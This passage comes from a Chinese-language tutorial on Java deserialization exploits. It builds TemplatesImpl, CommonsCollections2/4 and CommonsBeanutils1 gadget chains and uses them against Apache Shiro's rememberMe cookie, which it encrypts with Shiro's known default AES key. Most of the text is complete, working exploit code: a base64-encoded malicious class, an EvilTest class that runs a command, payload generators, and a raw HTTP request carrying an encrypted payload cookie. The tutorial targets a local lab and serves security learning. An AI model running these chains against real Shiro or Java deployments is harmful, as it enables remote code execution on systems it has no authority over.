        byte[] bytes = Base64.getDecoder().decode("yv66vgAAADQALAoABgAdCQAeAB8IACAKACEAIgcAIwcAJAEACXRyYW5zZm9ybQEAcihMY29tL3N1bi9vcmcvYXBhY2hlL3hhbGFuL2ludGVybmFsL3hzbHRjL0RPTTtbTGNvbS9zdW4vb3JnL2FwYWNoZS94bWwvaW50ZXJuYWwvc2VyaWFsaXplci9TZXJpYWxpemF0aW9uSGFuZGxlcjspVgEABENvZGUBAA9MaW5lTnVtYmVyVGFibGUBABJMb2NhbFZhcmlhYmxlVGFibGUBAAR0aGlzAQAYTGNsYXNzRXhhbXBsZS9UZW1wQ2xhc3M7AQAIZG9jdW1lbnQBAC1MY29tL3N1bi9vcmcvYXBhY2hlL3hhbGFuL2ludGVybmFsL3hzbHRjL0RPTTsBAAhoYW5kbGVycwEAQltMY29tL3N1bi9vcmcvYXBhY2hlL3htbC9pbnRlcm5hbC9zZXJpYWxpemVyL1NlcmlhbGl6YXRpb25IYW5kbGVyOwEACkV4Y2VwdGlvbnMHACUBAKYoTGNvbS9zdW4vb3JnL2FwYWNoZS94YWxhbi9pbnRlcm5hbC94c2x0Yy9ET007TGNvbS9zdW4vb3JnL2FwYWNoZS94bWwvaW50ZXJuYWwvZHRtL0RUTUF4aXNJdGVyYXRvcjtMY29tL3N1bi9vcmcvYXBhY2hlL3htbC9pbnRlcm5hbC9zZXJpYWxpemVyL1NlcmlhbGl6YXRpb25IYW5kbGVyOylWAQAIaXRlcmF0b3IBADVMY29tL3N1bi9vcmcvYXBhY2hlL3htbC9pbnRlcm5hbC9kdG0vRFRNQXhpc0l0ZXJhdG9yOwEAB2hhbmRsZXIBAEFMY29tL3N1bi9vcmcvYXBhY2hlL3htbC9pbnRlcm5hbC9zZXJpYWxpemVyL1NlcmlhbGl6YXRpb25IYW5kbGVyOwEABjxpbml0PgEAAygpVgEAClNvdXJjZUZpbGUBAA5UZW1wQ2xhc3MuamF2YQwAGQAaBwAmDAAnACgBABNIZWxsbyBUZW1wbGF0ZXNJbXBsBwApDAAqACsBABZjbGFzc0V4YW1wbGUvVGVtcENsYXNzAQBAY29tL3N1bi9vcmcvYXBhY2hlL3hhbGFuL2ludGVybmFsL3hzbHRjL3J1bnRpbWUvQWJzdHJhY3RUcmFuc2xldAEAOWNvbS9zdW4vb3JnL2FwYWNoZS94YWxhbi9pbnRlcm5hbC94c2x0Yy9UcmFuc2xldEV4Y2VwdGlvbgEAEGphdmEvbGFuZy9TeXN0ZW0BAANvdXQBABVMamF2YS9pby9QcmludFN0cmVhbTsBABNqYXZhL2lvL1ByaW50U3RyZWFtAQAHcHJpbnRsbgEAFShMamF2YS9sYW5nL1N0cmluZzspVgAhAAUABgAAAAAAAwABAAcACAACAAkAAAA/AAAAAwAAAAGxAAAAAgAKAAAABgABAAAADQALAAAAIAADAAAAAQAMAA0AAAAAAAEADgAPAAEAAAABABAAEQACABIAAAAEAAEAEwABAAcAFAACAAkAAABJAAAABAAAAAGxAAAAAgAKAAAABgABAAAAEgALAAAAKgAEAAAAAQAMAA0AAAAAAAEADgAPAAEAAAABABUAFgACAAAAAQAXABgAAwASAAAABAABABMAAQAZABoAAQAJAAAAPwACAAEAAAANKrcAAbIAAhIDtgAEsQAAAAIACgAAAA4AAwAAABUABAAWAAwAFwALAAAADAABAAAADQAMAA0AAAABABsAAAACABw=");
        TemplatesImpl templates = new TemplatesImpl();
        setFieldValue(templates, "_bytecodes", new byte[][]{bytes});
        setFieldValue(templates, "_name", "test");
        setFieldValue(templates, "_tfactory", new TransformerFactoryImpl());

        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(TrAXFilter.class),
                new InstantiateTransformer(new Class[]{Templates.class}, new Object[]{templates})
        };
        Transformer transformerChain = new ChainedTransformer(transformers);
        Map innerMap = new HashMap();

        Map outerMap = LazyMap.decorate(innerMap, transformerChain);
        Class clazz = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
        Constructor construct = clazz.getDeclaredConstructor(Class.class, Map.class);
        construct.setAccessible(true);
        InvocationHandler handler = (InvocationHandler) construct.newInstance(Retention.class, outerMap);
        Map proxyMap = (Map) Proxy.newProxyInstance(Map.class.getClassLoader(), new Class[]{Map.class}, handler);
        handler = (InvocationHandler) construct.newInstance(Retention.class, proxyMap);

        ByteArrayOutputStream barr = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(barr);
        oos.writeObject(handler);
        oos.close();

        System.out.println(barr);
        ObjectInputStream ois = new ObjectInputStream(new ByteArrayInputStream(barr.toByteArray()));
        Object o = (Object) ois.readObject();

    }
}
```

![](./images/73.webp)

# TemplatesImpl在Shiro中的利用

首先，让我们在本地搭一个shiro应用，这里直接使用p神的代码：<https://github.com/phith0n/JavaThings/tree/master/shirodemo>

然后下一份tomcat纯源码：<https://dlcdn.apache.org/tomcat/tomcat-9/v9.0.104/bin/apache-tomcat-9.0.104.zip>

这里我的版本是jdk 1.8.0_65，注意生成payload的jdk版本要和用tomcat搭的服务的版本一样，不然有可能打不通。

因为p神其实都帮我们把环境配好了，所以其实环境搭起来并不困难，首先git clone一下：

```
git clone https://github.com/phith0n/JavaThings/
```

打开之后会问你要不要自动load环境，你就同意就行

![](./images/74.webp)

然后在setting这里配一下我们的tomcat（点加号，然后选tomcat server，填一下tomcat路径即可）：

![](./images/75.webp)

然后配一下这个edit configurations

![](./images/76.webp)

选一个local的tomcat：

![](./images/77.webp)

然后按默认的来就行了，接着点一下这个fix：

![](./images/78.webp)

选第一个即可：

![](./images/79.webp)

最后直接run，就可以跳转到登录页面了：

![](./images/80.webp)

![](./images/81.webp)

然后终于可以大展拳脚了，账号是root，密码是secret，勾一下Remember me，可以看到有一个rememberMe的cookie

![](./images/82.webp)

Shiro 提供 `rememberMe` 功能，用于在关闭浏览器后，仍然能“记住”用户的登录状态。它的机制是：

- 登录成功时，将用户的身份信息进行序列化；
- 然后通过对称加密（AES）加密后，存储到客户端的 Cookie 中（默认名叫 `rememberMe`）；
- 用户下次访问时，Shiro 会读取 Cookie，并 解密+反序列化 来还原用户身份

Shiro 在解密 Cookie 后，会将其内容当成 Java 对象进行反序列化，但却没有做严格的类型检查或白名单限制。因此攻击者只要能构造一个恶意的序列化对象，然后使用 Shiro 使用的加密密钥进行加密Shiro，并将这个值放进 Cookie 中发给服务器，那么服务器会在接收到 Cookie 后解密并反序列化，最终触发恶意代码，因此流程就是：rememberMe的cookie值 –> Base64解码 –> AES解密 –> 反序列化。

这里我们先下一个有漏洞的[shiro 1.2.4](https://mvnrepository.com/artifact/org.apache.shiro/shiro-all/1.2.4)，那么现在的思路其实也很清晰了，把我们学习的CC链生成一个payload，用shiro的key加密再发给服务器，服务器就会反序列化然后执行我们的恶意代码，比如这个demo（这个CommonsCollections6是我们之前创的类，或者copy一下[p神](https://github.com/phith0n/JavaThings/blob/master/shiroattack/src/main/java/com/govuln/shiroattack/CommonsCollections6.java)的放在同一个包里就行）：

```
import org.apache.shiro.crypto.AesCipherService;
import org.apache.shiro.util.ByteSource;

import java.util.Base64;

public class attack1 {
    public static void main(String[] args) throws Exception {
        byte[] payload = new CommonsCollections6().getPayload("calc.exe");
        AesCipherService aes = new AesCipherService();
        byte[] key = Base64.getDecoder().decode("kPH+bIxk5D2deZiIxcaaaA==");
        ByteSource ciphertext = aes.encrypt(payload, key);
        System.out.printf(ciphertext.toString());
    }
}
```

可惜，报错了：

![](./images/83.webp)

在shiro里，如果反序列化流中包含非Java自身的数组，则会出现无法加载类的错误，因此CommonsCollections6无法利用，因为其中用到了Transformer数组，现在我们需要思考一种不含数组的Gadget，之前我们学习CC3的时候，其实还是用到了TemplatesImpl和InvokerTransformer，因此需要用到Transformer数组，所以仍然打不通。

这里我们可以学习[wh1s3p1g](https://www.anquanke.com/post/id/192619)的打法，那就是CC6里的TiedMapEntry，当时我们只关注了它的构造方法，以及使用getValue触发get：

![](./images/84.webp)

当时我们的key是随便传的，而现在由于不能使用数组，ChainedTransformer是用不了了，我们该怎么实现恶意对象与恶意对象之间的连接呢？非常恰好，getValue会触发`this.map.get(this.key)`，而当我们传入一个LazyMap，LazyMap的get方法实际上直接对key进行了transform：

![](./images/85.webp)

那么之前CC6链子的代码这里其实可以简化：

```
Transformer[] transformers = new Transformer[]{
 new ConstantTransformer(obj),
 new InvokerTransformer("newTransformer", null, null)
};
```

我们其实完全不需要 `new ConstantTransformer(obj)` 这一步，只需要把恶意对象传入作为key就可以了，那么现在的数组长度变成了1，自然也不需要数组了。

首先，我们参考cc3构造TemplatesImpl 的链子：

```
TemplatesImpl templates = new TemplatesImpl();
setFieldValue(templates, "_bytecodes", new byte[][]{bytes});
setFieldValue(templates, "_name", "test");
setFieldValue(templates, "_tfactory", new TransformerFactoryImpl());
```

接着接入cc3的链子，但注意这里我们需要写一个恶意类，因为是要放入TemplatesImpl加载，所以得继承AbstractTranslet：

```
package shiroTest;

import com.sun.org.apache.xalan.internal.xsltc.DOM;
import com.sun.org.apache.xalan.internal.xsltc.TransletException;
import com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet;
import com.sun.org.apache.xml.internal.dtm.DTMAxisIterator;
import com.sun.org.apache.xml.internal.serializer.SerializationHandler;

import java.io.IOException;

public class EvilTest extends AbstractTranslet {
    @Override
    public void transform(DOM document, SerializationHandler[] handlers) throws TransletException {

    }

    @Override
    public void transform(DOM document, DTMAxisIterator iterator, SerializationHandler handler) throws TransletException {

    }

    public EvilTest() throws IOException {
        super();
        Runtime.getRuntime().exec("calc.exe");
    }
}
```

这里用到了`javassist`，这是一个字节码操纵的第三方库，可以帮助我们将恶意类生成字节码再交给 TemplatesImpl：

```
ClassPool pool = ClassPool.getDefault();
CtClass clazzz = pool.get("EvilTest");
byte[] code = clazzz.toBytecode();
```

最后完整的代码如下：

```
package shiroTest;

import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import javassist.ClassPool;
import javassist.CtClass;
import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import org.apache.commons.collections.map.LazyMap;
import org.apache.shiro.crypto.AesCipherService;
import org.apache.shiro.util.ByteSource;

import java.io.ByteArrayOutputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.util.Base64;
import java.util.HashMap;
import java.util.Map;

public class attack2 {
    public static void setFieldValue(Object obj, String fieldName, Object value) throws Exception {
        Field field = obj.getClass().getDeclaredField(fieldName);
        field.setAccessible(true);
        field.set(obj, value);
    }

    public static void main(String[] args) throws Exception {
        ClassPool pool = ClassPool.getDefault();
        CtClass clazzz = pool.get("EvilTest");
        byte[] code = clazzz.toBytecode();
        TemplatesImpl obj = new TemplatesImpl();
        setFieldValue(obj, "_bytecodes", new byte[][]{code});
        setFieldValue(obj, "_name", "HelloTemplatesImpl");
        setFieldValue(obj, "_tfactory", new TransformerFactoryImpl());
        // faketransformer防止构造时触发
        Transformer faketransformer = new InvokerTransformer("getClass", null, null);
        // CC6pro
        Map innerMap = new HashMap();
        Map outerMap = LazyMap.decorate(innerMap, faketransformer);
        // key传入恶意TemplatesImpl对象
        TiedMapEntry tme = new TiedMapEntry(outerMap, obj);
        HashMap expMap = new HashMap();
        expMap.put(tme, "value");
        outerMap.clear();
        //将faketransformer改造，iMethodName换成newTransformer触发链子
        setFieldValue(faketransformer, "iMethodName", "newTransformer");

        // 生成序列化字符串
        ByteArrayOutputStream barr = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(barr);
        oos.writeObject(expMap);
        oos.close();

        // shiro数据生成
        AesCipherService aes = new AesCipherService();
        byte[] key = Base64.getDecoder().decode("kPH+bIxk5D2deZiIxcaaaA==");
        ByteSource ciphertext = aes.encrypt(barr.toByteArray(), key);
        System.out.printf(ciphertext.toString());
    }
}
```

![](./images/86.webp)

最后发包即可，注意cookie里不要带那个jsessionid：

```
GET /shirodemo_war/login.jsp;jsessionid=9F501E9D8F627986EB016F32C3738C4A HTTP/1.1
Host: localhost:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:137.0) Gecko/20100101 Firefox/137.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate, br
Origin: http://localhost:8080
DNT: 1
Sec-GPC: 1
Connection: close
Referer: http://localhost:8080/shirodemo_war/login.jsp;jsessionid=9F501E9D8F627986EB016F32C3738C4A
Cookie: rememberMe=ShvUbGVpAyg+IP1UyVTfFJqUxHgYWYgSDEyy5Cznyx+x0JtIkDC5BxN7gxwpMupsmC3Hd3YMqz3BOELOq9bSBeQ+zp3kEXcVXOzbwthgIrjRuClUhv7pA0NyTRSQdTK/4CrcXNZPtd2Ysq2V39bFs1QSbUo3S3iN56wMDjG8f4wX41oWZ8xajixQD+VDYYu4Qc5hQCDQmkPnxf36y0PfPEMX/C/IR+vFAZ0RxgDFUpo6ho4K2dsKyeZ7mbv0VbbnPpwp8wf/LPFyDqVV+PvR0Aw2fYoDXGBe8OPqTxkJBqmJKQd4mDXjX82mFBWYSyl4CZRiq+9MWihEI/Ptwbd/5s0/3gy+HXBIlsGQ9hiIQFy5gXLehiAkxzOz4/07W3iC6qC6A94a66M+jddPlMiK6doX0ZzsGUzDCwB8sVXrjIY/Q3HKp8DpZ9JZDjYl9r1RJ6+MYNlSiQUdYAcU54nMWbA4y/jXDWUi/XV5tZ5pcyUWOfC0Lib6O3Z6OzRpQVBNwbw7O98W7MqSEYYru+iB6QkYbixWIv8FXqMrUW0+Dl85X5fQCNnp6bu71ZPNi4GdyxMlT/z94uHvHCk0hfbGo5MFvhmpRjXnqNydqmg6EC8aQfzg/A3osRlMdu2bQPANTeChne/pbzrhM5xcBcQbqHoQfuwu5XlS5qwVIG4ZKmY0k52VJaexe71UKSIhmqCwKpVOS6x0Nsqj8a2mp1BjE9MR36zNT8w1Qc4SJ9Ep9BBN/HaLHpKUcPuCIWvEahCC9jiwLKiWQD/ipHJlxWEWa+iDXecLO/SEjGqAxwg/WQOcYf7Bp+A4I3V5Z3n7ZsfdlP01jFe/64ODiCoYVBA7HtqnJEdOhdQA+WaGG2wf517S1P/O6cY/A07TVoJ5TsNLzi2PEw54RyXm/acqA53sp8Zr5+dtf4T83VFeJPimBXwTQQ7HaR8LvF6aggPc6GR8Fj4Z6fsj7j3fn2sSEToz1h2JmAocUcYy6zWf7ZHE6nHEUAQApZppi+4w6fRjrF4yA2yUIGcAfWZGuaXsTJZYidVgJQyeApp9qZFm5P7FLkeZtiJ12rPz2Bqws1Ty45xJ80lh+c2nnMWPbhBA3NrOMgnm+y1hKlzRcXc8ZB0UsCNQlsP6NaFOzL3OB5c0AlSKq5IY/g4LQiY//hQzubzd2eDMPveks4hCy+oIQHUC2S0ep9skxbpAXnHu5q/vBOvxOrK06dg1OG0WbgRMKXYyDKGmik07HNaZ9yK3Ofbw9LjE1WSLVFudN8QMuHPg5gbL0P0q40wfZMF0HMW4uIupLa2mHHC7mm9l/s6v8/GdNJI62nFK7uOAkzN/2d+v2a7gxt5ZfeW0PiCywjYpPN3M4jzyvhOpppR1NHK7ZTrSGdgs5X56Yw9SIaJg+MBTMIvibb6ZWJAIKQhw7xudpj6ar5gs2wBu/+PTNaXL6+2pmXUqzASrzD8HAf91XTVPEvffDm7RYv5jraoWsaWCKS/keeJXLm5y+G72pRn0eyJYiGsAR8RzbXI6o8Xz5kVeBX6qzR4nvxaDoiNaovh7uXsSA/lxj635+NYdGMw5XA7qTbT44ZxDYX0lWOCzGnfapyvuC9pXdXKkGG2b5VV1E7ZyqoSiwKo641vqmzW9norWooqCRsXoc4B4A2nofLdhDygle1MsiZV+ER0J8BLDDMEV6VKVeB3KYkt9A/h3H8700fjVaMxOh+o0sidNvHcOqHeEX+DFqbLf54imCBKcvoO1CNAFk2IKhbVA6+bvL4ae8dU/y6y8wyvuKJxOjtm9PjSLDaye1Z7zgMsj2jiXBbRFUh/oEgdH9lHv+pH11Ky9Oh9vGtpKUHv45galNY2lwaOt8uG5pqxW6VS8hp4t/W+b72wcxPGn849O4iQOLaWe7JJbVz6iJpYW8FizStowgKyk8wg3aE1hDfWsrrXtp2EiruVdaUKNYGJKW9jHOZogx3N31rLuU1OpMNSiSoxQHInXyKbFocPevHLocgT2I5iUmOoBUyULTuUxjBYy9Prqf8GaUVuFyZ3fumSZVMmRAlEqIplJvv6j4hMzcLKrZcK0zKPHn7wVedsDDksGmbADS3+I64bhl8LW98SI+4gdTcjn1W4JrrnyYoMxeKE8c5JIbeZ0e+hHtyIy85jvU1T/EfwjO5ynG3BHOMEBvWXKOWZ17KPxmg6GIjqLf1gyzc8pWyzhQeffxtvemkQvHPT5NLmIByYcVidLKg6CuR4fUVYBofxJLvhrG1s0xzBgtOqy9WxYB1Jq58PLjRsYzZ4HUtTEY5REV+30+q3RJec7g45I96zmWIqKmIESWdMOT+C8sW7M11AGnXn0bKFPDqcFh8LzoMmM1Lji1etnPemBvK+mDVD/9TpOLlDLzVkUWEQiJSoBVguKKDQdJNZo0Kq9Q//ks6tvQZIg+2tqj2WeVfrpED4d3zggre2WaEYxe0BdIr9VIiSewRLTExgMz0w/1lzX+9L/9HzwT8yldFhJl7vbtGmEgOAE2Jv2mXPbKNUM+l5D5TnOOxe1kwtiZSegEqA4hVw0XdwrsaKBC8D9CzU7P/7cmIRyctvXzKG2rOf3zWxILosj/yfCZTwL0756AX6fbrwJkTZMHf+vJITA1fcedntc0yUr/2ygbyRP+PKb2l6rOUB5yUEcvIZapQctDI82jP2ZnsZMOQ0HcrtQUPqEsRs2uGVIe2y0fmajXG20ztdpdOp152+GBdkxKbZQkvgl69S4vxGwI4fS+lqon142T7tuGhzMG3l/6CG+TanUI/WdJ448cAEwZ+BYje0JyrCjfLj9jLX33if7ruauEPU7+GBKY+QlS22/sg7cInfdFoUgdb6MwRG+OO6RYShc/eCERapZt7QCZdSZrdLotTC7K4eZSfISN2VRwWIQCXasQ5mY38rMb48gnrNXdclYWzOI2Ein96rRpCz7nbD/Vcat
Upgrade-Insecure-Requests: 1
Priority: u=0, i
```

![](./images/87.webp)

# CommonsCollections4

Apache Commons Collections有两个分⽀版本：

- commons-collections:commons-collections
- org.apache.commons:commons-collections4

前者是老的包，版本号是3.2.1，后者是2013年推出的新版本，版本号是4.0。对于我们安全研究员而言，最大的区别就是 `LazyMap.decorate` 没了，被换成了 `LazyMap.lazyMap` ，因此也就是换个名字的事儿，CC3的链子换一下名字也还是能打通，包括CC1和CC3。

而yso为 org.apache.commons:commons-collections4 准备了两条新的利用链，那就是CC2和CC4，在CC里找Gadget，其实能直接抽象成从 `Serializable#readObject()` 寻找到 `Transformer#transform()` 调用链的过程，而当我们看到yso的CC2的Gadget，可以看到它是通过 `PriorityQueue` 和 `TransformingComparator` 实现的这个过程：

```
   Gadget chain:
      ObjectInputStream.readObject()
         PriorityQueue.readObject()
            ...
               TransformingComparator.compare()
                  InvokerTransformer.transform()
                     Method.invoke()
                        Runtime.exec()
```

首先， `TransformingComparator` 的 `compare` 方法调用了 transform：

![](./images/88.webp)

而 `java.util.PriorityQueue` ，它有一个自己的 `readObject()`，其中调用了 `heapify` ：

![](./images/89.webp)

我们再跟一下这个 `heapify`，它调用了 `siftDown` :

![](./images/90.webp)

再跟这个 `siftDown` ，它调用了 `siftDownUsingComparator`：

![](./images/91.webp)

而这个 `siftDownUsingComparator` 就调用了 `compare` ，非常美妙，直接串起来了

![](./images/92.webp)

现在开始愉快的编写POC，首先和之前一样创建transformer：

```
Transformer[] faketransformer = new Transformer[]{new ChainedTransformer(new Transformer[]{ new ConstantTransformer(1) })};

        Transformer[] transformers = new Transformer[] {
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod", new Class[] {
                        String.class, Class[].class }, new Object[] {
                        "getRuntime", new Class[0] }),
                new InvokerTransformer("invoke", new Class[] {
                        Object.class, Object[].class }, new Object[] {
                        null, new Object[0] }),
                new InvokerTransformer("exec",
                        new Class[] { String.class }, new String[]{"calc.exe"}),
                new ConstantTransformer(1) };

// 传入fake防止序列化时执行
        Transformer transformerChain = new ChainedTransformer(faketransformer);
        Map innerMap = new HashMap();
        Map outerMap = LazyMap.decorate(innerMap, transformerChain);
```

接着创建一个 comparator，把 transformerChain 传进去

```
Comparator comparator = new TransformingComparator(transformerChain);
```

接着实例化 PriorityQueue，注意，因为 compare 需要在两个东西之间比较，所以自然也需要传入两个单位，第一个参数随便写就行，第二个参数写我们的comparator，这样在comparator.compare的时候，就会触发 `TransformingComparator#transform` ，然后随便加两个数字进去来填充这个优先队列：

```
PriorityQueue queue = new PriorityQueue(2, comparator);
queue.add(1);
queue.add(2);
```

最后设置恶意 transformer 即可：

```
setFieldValue(transformerChain, "iTransformers", transformers);
```

![](./images/93.webp)

当然，这里我们也不妨思考一下如何构造一个无数组的利用链，这样就能用在shiro里也打通了。

首先创建 `TemplatesImpl` 对象：

```
TemplatesImpl obj = new TemplatesImpl();
setFieldValue(obj, "_bytecodes", new byte[][]{code});
setFieldValue(obj, "_name", "HelloTemplatesImpl");
setFieldValue(obj, "_tfactory", new TransformerFactoryImpl());
```

接着创建人畜无害的 `InvokerTransformer`，用它对Comparator实例化：

```
Transformer transformer = new InvokerTransformer("toString", null, null);
Comparator comparator = new TransformingComparator(transformer);
```

然后实例化 `PriorityQueue`，添加恶意的 `TemplatesImpl` 对象 ：

```
PriorityQueue queue = new PriorityQueue(2,comparator);
queue.add(obj);
queue.add(obj);
```

为什么这里使用 `queue.add(obj)` 而不是add(1)呢？因为我们使用 `TemplatesImpl` 取代了 `ChainedTransformer` ，那如何接受我们构造的obj呢？其实在 `Comparator#compare()` 时，队列⾥的元素将作为参数传⼊ `transform()` ⽅法，这就是传给 `TemplatesImpl#newTransformer` 的参数，所以我们最后传入 `TemplatesImpl` 对象，就会成功进入 `TemplatesImpl#newTransformer` 进而触发链子：

![](./images/94.webp)

最后完整代码：

```
package com.CC;

import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import javassist.ClassPool;
import javassist.CtClass;
import org.apache.commons.collections4.Transformer;
import org.apache.commons.collections4.comparators.TransformingComparator;
import org.apache.commons.collections4.functors.InvokerTransformer;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.util.Comparator;
import java.util.PriorityQueue;

public class newCC2 {
    public static void setFieldValue(Object obj, String fieldName, Object value) throws Exception {
        Field field = obj.getClass().getDeclaredField(fieldName);
        field.setAccessible(true);
        field.set(obj, value);
    }

    public static void main(String[] args) throws Exception {
        ClassPool pool = ClassPool.getDefault();
        pool.insertClassPath("C:\\Users\\24254\\Desktop\\java笔记\\java-top-speed\\src\\shiroTest");
        CtClass clazzz = pool.get("EvilTest");
        byte[] code = clazzz.toBytecode();
        TemplatesImpl obj = new TemplatesImpl();
        setFieldValue(obj, "_bytecodes", new byte[][]{code});
        setFieldValue(obj, "_name", "HelloTemplatesImpl");
        setFieldValue(obj, "_tfactory", new TransformerFactoryImpl());
        // 无害transformer防止构造时触发
        Transformer transformer = new InvokerTransformer("toString", null, null);
        Comparator comparator = new TransformingComparator(transformer);
        PriorityQueue queue = new PriorityQueue(2, comparator);
        queue.add(obj);
        queue.add(obj);
        setFieldValue(transformer, "iMethodName", "newTransformer");

        ByteArrayOutputStream barr = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(barr);
        oos.writeObject(queue);
        oos.close();

        System.out.println(barr);
        ObjectInputStream ois = new ObjectInputStream(new ByteArrayInputStream(barr.toByteArray()));
        Object o = (Object) ois.readObject();
    }
}
```

![](./images/95.webp)

# CommonsBeanutils1

**Apache Commons BeanUtils** 是一个 Java 工具库，主要用来简化操作 JavaBean 的过程，比如：

- 快速设置/获取 JavaBean 的属性
- 支持通过字符串动态设置属性（甚至嵌套对象的属性）
- 复制对象的属性到另一个对象
- 类型转换（比如把字符串 `"123"` 转成 int）

而它提供了一个静态方法 `PropertyUtils.getProperty` ，让使用者可以直接调用任意JavaBean的getter方法，这里我下了一个[1.8.3](https://mvnrepository.com/artifact/commons-beanutils/commons-beanutils/1.8.3)的，然后补了一个[commons-logging-1.2.jar](https://mvnrepository.com/artifact/commons-logging/commons-logging/1.2)，比如下面这个代码例子：

我们首先创建一个Cat.java：

```
package com.CB;

public class Cat {
    private String name = "胖宝宝";

    public String getName() {
        return name;
    }

    public void setName(String name) {
        this.name = name;
    }
}
```

然后再写一个getPropertyTest.java，我们直接使用 `PropertyUtils` 来调用 getter 获取 Cat 里的 name 属性（但注意，如果那个类里没写 `getXxx()`，它是取不到的）：

```
package com.CB;

import org.apache.commons.beanutils.PropertyUtils;

public class getPropertyTest {
    public static void main(String[] args) throws Exception {
        System.out.println(PropertyUtils.getProperty(new Cat(), "name"));
    }
}
```

![](./images/96.webp)

回到今天的主题 CB 链，我们的入口点其实还是 `PriorityQueue` ，因为它在反序列化后为了保证有序会自动调用一次比较器的 `compare`，而CB链本身其实就是想一个新的方法利用 `java.util.Comparator` ，思考如何触发 `transform` 执行恶意代码，而 CB 链中我们的触发点就在 `org.apache.commons.beanutils.BeanComparator`，这就是 `commons-beanutils` 提供的比较两个JavaBean是否相等的类，里面有一个 `java.util.Comparator` 接口：

![](./images/97.webp)

简单分析一下逻辑，如果property不为null，那么就会执行 `PropertyUtils.getProperty` 调用JavaBean的getter方法去获取值进行 `compare`，现在我们实际上就能对任意方法进行 get 调用，那有没有什么 get 方法能执行恶意代码呢？有的，那就是我们熟悉的 `TemplatesImpl` ，其实在 `TemplatesImpl#newTransformer()` 的上面还有一层，那就是 `TemplatesImpl#getOutputProperties()`，它可是能调用 `newTransformer` 的，而它是符合JavaBean的getter的定义的，当然也能被我们利用上：

![](./images/98.webp)

此时对于 `PropertyUtils.getProperty(o1, this.property)`，只要 o1 是一个 `TemplatesImpl` ，`this.property` 是 `OutputProperties` ，那么就会自动调用 `getOutputProperties` ，从而执行代码，这也就能接上我们之前的 CC2 链子了。

老套路，首先创建 `TemplatesImpl` 对象：

```
TemplatesImpl obj = new TemplatesImpl();
setFieldValue(obj, "_bytecodes", new byte[][]{code});
setFieldValue(obj, "_name", "HelloTemplatesImpl");
setFieldValue(obj, "_tfactory", new TransformerFactoryImpl());
```

接着实例化一个 `BeanComparator` ：

```
final BeanComparator comparator = new BeanComparator();
```

然后用这个 `comparator` 实例化优先队列 `PriorityQueue`

```
final PriorityQueue<Object> queue = new PriorityQueue<Object>(2, comparator);
// stub data for replacement later
queue.add(1);
queue.add(1);
```

这里我们需要把 `TemplatesImpl` 对象传入 `PriorityQueue` 的 `queue`，把 `BeanComparator` 传入 `PriorityQueue` 的 `comparator`，这样当我们把 `property` 传值为 `outputProperties`，就会调用 `getProperty` 从而触发 `TemplatesImpl#getOutputProperties()` 进入到利用链：

```
setFieldValue(comparator, "property", "outputProperties");
setFieldValue(queue, "queue", new Object[]{obj, obj});
```

完整的代码：

```
package com.CB;

import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import javassist.ClassPool;
import javassist.CtClass;
import org.apache.commons.beanutils.BeanComparator;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.util.PriorityQueue;

public class CB1 {
    public static void setFieldValue(Object obj, String fieldName, Object
            value) throws Exception {
        Field field = obj.getClass().getDeclaredField(fieldName);
        field.setAccessible(true);
        field.set(obj, value);
    }

    public static void main(String[] args) throws Exception {
        ClassPool pool = ClassPool.getDefault();
        pool.insertClassPath("C:\\Users\\24254\\Desktop\\java笔记\\java-top-speed\\src\\shiroTest");
        CtClass clazzz = pool.get("EvilTest");
        byte[] code = clazzz.toBytecode();
        TemplatesImpl obj = new TemplatesImpl();
        setFieldValue(obj, "_bytecodes", new byte[][]{code});
        setFieldValue(obj, "_name", "HelloTemplatesImpl");
        setFieldValue(obj, "_tfactory", new TransformerFactoryImpl());
        BeanComparator comparator = new BeanComparator();
        PriorityQueue queue = new PriorityQueue(2, comparator);
        // stub data for replacement later
        queue.add(1);
        queue.add(1);
        setFieldValue(comparator, "property", "outputProperties");
        setFieldValue(queue, "queue", new Object[]{obj, obj});
        ByteArrayOutputStream barr = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(barr);
        oos.writeObject(queue);
        oos.close();
        System.out.println(barr);
        ObjectInputStream ois = new ObjectInputStream(new ByteArrayInputStream(barr.toByteArray()));
        Object o = (Object) ois.readObject();
    }
}
```

![](./images/99.webp)

现在我们来思考如何在shiro里利用CB1链，我们看p神的shiro demo里，其实是有一个 CC 依赖的，我们先点右边的maven：

![](./images/100.webp)

再点一下shirodemo就看到了，有一个CC 3.2.1：

![](./images/101.webp)

这里我们去 pom.xml 里把这个依赖删了：

![](./images/102.webp)

再打开，就可以看到原本的CC 3.2.1没了，多了一个 CB 1.8.3

![](./images/103.webp)

因此其实一般的shiro环境是没有CC的，想打通只能靠 CB ，但想要直接靠我们之前的poc打通有几个坑点，这里p神也说明了，首先CB版本必须一致：

